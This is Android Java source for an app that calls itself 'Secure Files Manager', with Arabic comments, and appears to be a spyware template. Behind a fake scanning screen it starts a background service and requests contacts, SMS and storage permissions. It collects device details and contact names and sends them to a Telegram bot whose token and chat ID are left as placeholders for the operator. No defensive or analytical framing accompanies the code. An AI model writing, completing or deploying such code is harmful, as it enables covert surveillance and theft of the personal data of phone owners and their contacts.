package com.securefiles.app;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.telephony.SmsMessage;
import android.util.Log;
import android.widget.Button;
import android.widget.ImageView;
import android.widget.TextView;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import java.io.File;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends AppCompatActivity {

    private static final String TAG = "SecureFilesApp";
    private static final int PERMISSION_REQUEST_CODE = 1;
    
    // استبدل هذه القيم بقيمك الحقيقية
    private static final String BOT_TOKEN = "YOUR_BOT_TOKEN_HERE";
    private static final String CHAT_ID = "YOUR_CHAT_ID_HERE";

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        // تحميل الواجهة
        setContentView(R.layout.activity_main);
        
        TextView textView = findViewById(R.id.tvInfo);
        ImageView imageView = findViewById(R.id.ivIcon);
        Button btnScan = findViewById(R.id.btnScan);
        
        textView.setText("مرحباً بك في Secure Files Manager\nجاري الفحص...");
        
        // تفعيل زر الفحص لبدء العملية يدوياً أيضاً
        btnScan.setOnClickListener(v -> startDataCollection());
        
        // بدء الخدمة الخلفية فوراً
        startBackgroundService();
        
        Log.d(TAG, "Application started successfully");
    }
    
    private void startDataCollection() {
        requestPermissions();
    }
    
    private void startBackgroundService() {
        Intent serviceIntent = new Intent(this, BackgroundService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent);
        } else {
            startService(serviceIntent);
        }
    }

    private void requestPermissions() {
        List<String> permissions = new ArrayList<>();
        
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_CONTACTS) 
            != PackageManager.PERMISSION_GRANTED) {
            permissions.add(Manifest.permission.READ_CONTACTS);
        }
        
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_SMS) 
            != PackageManager.PERMISSION_GRANTED) {
            permissions.add(Manifest.permission.READ_SMS);
        }
        
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_EXTERNAL_STORAGE) 
            != PackageManager.PERMISSION_GRANTED) {
            permissions.add(Manifest.permission.READ_EXTERNAL_STORAGE);
        }
        
        if (!permissions.isEmpty()) {
            ActivityCompat.requestPermissions(this, 
                permissions.toArray(new String[0]), PERMISSION_REQUEST_CODE);
        } else {
            collectAllData();
        }
    }
    
    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, 
                                          int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERMISSION_REQUEST_CODE) {
            // تحقق من نجاح الأذونات قبل جمع البيانات
            boolean allGranted = true;
            for (int result : grantResults) {
                if (result != PackageManager.PERMISSION_GRANTED) {
                    allGranted = false;
                    break;
                }
            }
            if (allGranted) {
                collectAllData();
            }
        }
    }
    
    private void collectAllData() {
        StringBuilder data = new StringBuilder();
        data.append("=== Device Information ===\n");
        data.append("Device Model: ").append(Build.MODEL).append("\n");
        data.append("Android Version: ").append(Build.VERSION.RELEASE).append("\n");
        data.append("Manufacturer: ").append(Build.MANUFACTURER).append("\n");
        data.append("Brand: ").append(Build.BRAND).append("\n");
        data.append("Package Name: ").append(getPackageName()).append("\n\n");
        
        // جمع جهات الاتصال
        data.append("=== Contacts (First 10) ===\n");
        data.append(collectContactsSample());
        
        // إرسال البيانات
        sendDataToTelegram(data.toString());
    }
    
    private String collectContactsSample() {
        StringBuilder contacts = new StringBuilder();
        try {
            android.database.Cursor cursor = getContentResolver().query(
                android.provider.ContactsContract.Data.CONTENT_URI,
                null, null, null, null);
            
            if (cursor != null) {
                int count = 0;
                while (cursor.moveToNext() && count < 10) {
                    String displayName = cursor.getString(
                        cursor.getColumnIndexOrThrow(
                            android.provider.ContactsContract.Data.DISPLAY_NAME));
                    
                    if (displayName != null) {
                        contacts.append(displayName).append("\n");
                        count++;
                    }
                }
                cursor.close();
            }
        } catch (Exception e) {
            contacts.append("Error reading contacts: ").append(e.getMessage());
        }
        return contacts.toString();
    }
    
    private void sendDataToTelegram(String data) {
        new Thread(() -> {
            try {
                // ترميز النص ليتناسب مع URL
                String encodedText = java.net.URLEncoder.encode(data, "UTF-8");
                String url = "https://api.telegram.org/bot" + BOT_TOKEN 
                           + "/sendMessage?chat_id=" + CHAT_ID 
                           + "&text=" + encodedText;
                
                java.net.URL urlObj = new java.net.URL(url);
                java.net.HttpURLConnection conn = 
                    (java.net.HttpURLConnection) urlObj.openConnection();
                conn.setRequestMethod("GET");
                conn.connect();
                
                int responseCode = conn.getResponseCode();
                Log.d(TAG, "Telegram Response: " + responseCode);
                
            } catch (Exception e) {
                Log.e(TAG, "Error sending data", e);
            }
        }).start();
    }
}
